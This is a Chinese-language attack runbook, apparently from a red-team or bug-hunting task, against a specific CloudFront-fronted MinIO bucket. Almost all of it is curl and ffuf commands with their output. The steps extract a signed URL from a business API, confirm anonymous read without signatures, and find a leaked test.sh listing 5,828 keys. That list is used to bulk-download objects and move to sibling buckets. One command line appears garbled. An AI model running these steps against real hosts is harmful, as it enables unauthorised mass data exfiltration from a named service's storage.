# CloudFront → MinIO：对象层匿名读 + 桶根 test.sh 泄露全量 key

metric: 只 GET，零凭据，零签名。命中证明 = 去掉签名仍 200 且随机 key 404 NoSuchKey。

TARGET=https://1113fz653.y3876er0.top
CDN=https://d3q1tc4cn3oyfv.cloudfront.net      # 从业务接口返回值里取，不要猜
BUCKET=website-images                          # = CDN 路径第一段

## 0) 找一个真实对象 URL（业务元数据接口是天然分发器）
# 内网源站 5xx 时经 r.jina.ai 中继；URL 里的 % 需二次编码为 %25
curl -s --noproxy '*' -i \
  -H 'X-Goog-Authuser: 241' -H 'Hoti-cookie: 1' \
  "https://sdffcsdffsdcsdf.kanglvzhiyin.com/api/app/AppDataInfo/8mvh1opdh8e4yc/?data=85xO1JbbjkdSgsQT%252FrA9LQ1qfISFZJ3ljmN%252BsYTm%252ByN1Lv%252FEgtKVLuMv4az7wiGC"
# → 200 {"msg":"操作成功","code":200,"data":{"icon":"https://d3q1tc4cn3oyfv.cloudfront.net/website-images/06ld9lxs3bl88b5l_icon.png?X-Amz-Credential=wy9873acdm%2F20261114%2Fus-east-1%2Fs3%2Faws4_request&X-Amz-Expires=36000&...","resourcOssUrl":"https://d3q1tc4cn3oyfv.cloudfront.net"}}
# 拿到：AKID=wy9873acdm、region=us-east-1、TTL=36000s。AKID 是公开值，secret 不出现在 URL 里。

## 1) 基线：签名 URL 直 GET（应 200 + magic 89504e47）
curl -s --noproxy '*' -D - -o base.png \
  "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/06ld9lxs3bl88b5l_icon.png?X-Amz-Credential=...&X-Amz-Signature=..."
# HTTP/2 200 | content-type: image/png | content-length: 26622 | server: MinIO | via: ...cloudfront.net (CloudFront)
xxd -l 8 base.png   # 89504e47 = PNG

## 2) 定性：同一 path 去掉全部签名 query
curl -s --noproxy '*' -D - -o anon.png \
  "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/06ld9lxs3bl88b5l_icon.png"
# 仍 200 / image/png / 26622B（x-cache: Hit）→ 匿名读成立
cmp base.png anon.png && echo SAME

## 3) 阴性对照：随机 key 必须 404 NoSuchKey，并回显源桶名
curl -s --noproxy '*' -i \
  "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/zzzznotexist_1794625438.png"
# HTTP/2 404 <Error><Code>NoSuchKey</Code>...<BucketName>website-images</BucketName>
# 回 200 HTML / 统一 403 → 判定作废（兜底页或边缘拦截）

## 4) 列举面判定（通常 403，不影响利用）
curl -s --noproxy '*' -i \
  "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/?list-type=2&prefix="
# HTTP/2 403 <Code>AccessDenied</Code><BucketName>website-images</BucketName>

## 5) 桶根遗留运维物（本次的关键）
for f in test test.sh sync.sh .DS_Store index.html; do
  printf '%-12s ' "$f"
  curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' \
    "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/$f"
done
# test     → 200 text/plain      "...ART-TASK-380-B d13 CDN injection PoC bucket=website-images key=test"
# test.sh  → 200 application/x-sh 550635   ← 命中
# .DS_Store→ 200（若有，另起一路）

curl -s --noproxy '*' \
  "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/test.sh" -o test.sh
head -1 test.sh
# ossutil cp --disable-ignore-error -f --focommand execution validation oss://hk-website-img-h/kvebjuoerl5eiiab_publicity.png .
# → 泄露阿里云源桶名 hk-website-img-h + 全部 5828 行 key

## 6) 清单→字典→批量拖取
grep -oE 'oss://[^/]+/[^ ]+' test.sh | sed 's#oss://[^/]*/##' | sort -u > keys.txt
wc -l keys.txt          # 5828
ffuf -mc 200 -w keys.txt \
  -u "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/FUZZ" -t 20 -s
# 命中 1174 个 200：892 *_icon.png + 282 *_publicity.png
curl -s --noproxy '*' -o o.png \
  "https://d3q1tc4cn3oyfv.cloudfront.net/website-images/01dn5rxqfbxdkh4a_icon.png"
# 200 / image/png / 347643B

## 7) 横向：CDN 路径第一段即桶名，换桶名即可跨桶
# 兄弟桶 /pt1-website-images/test → 200 "ART-TASK-380-C ..."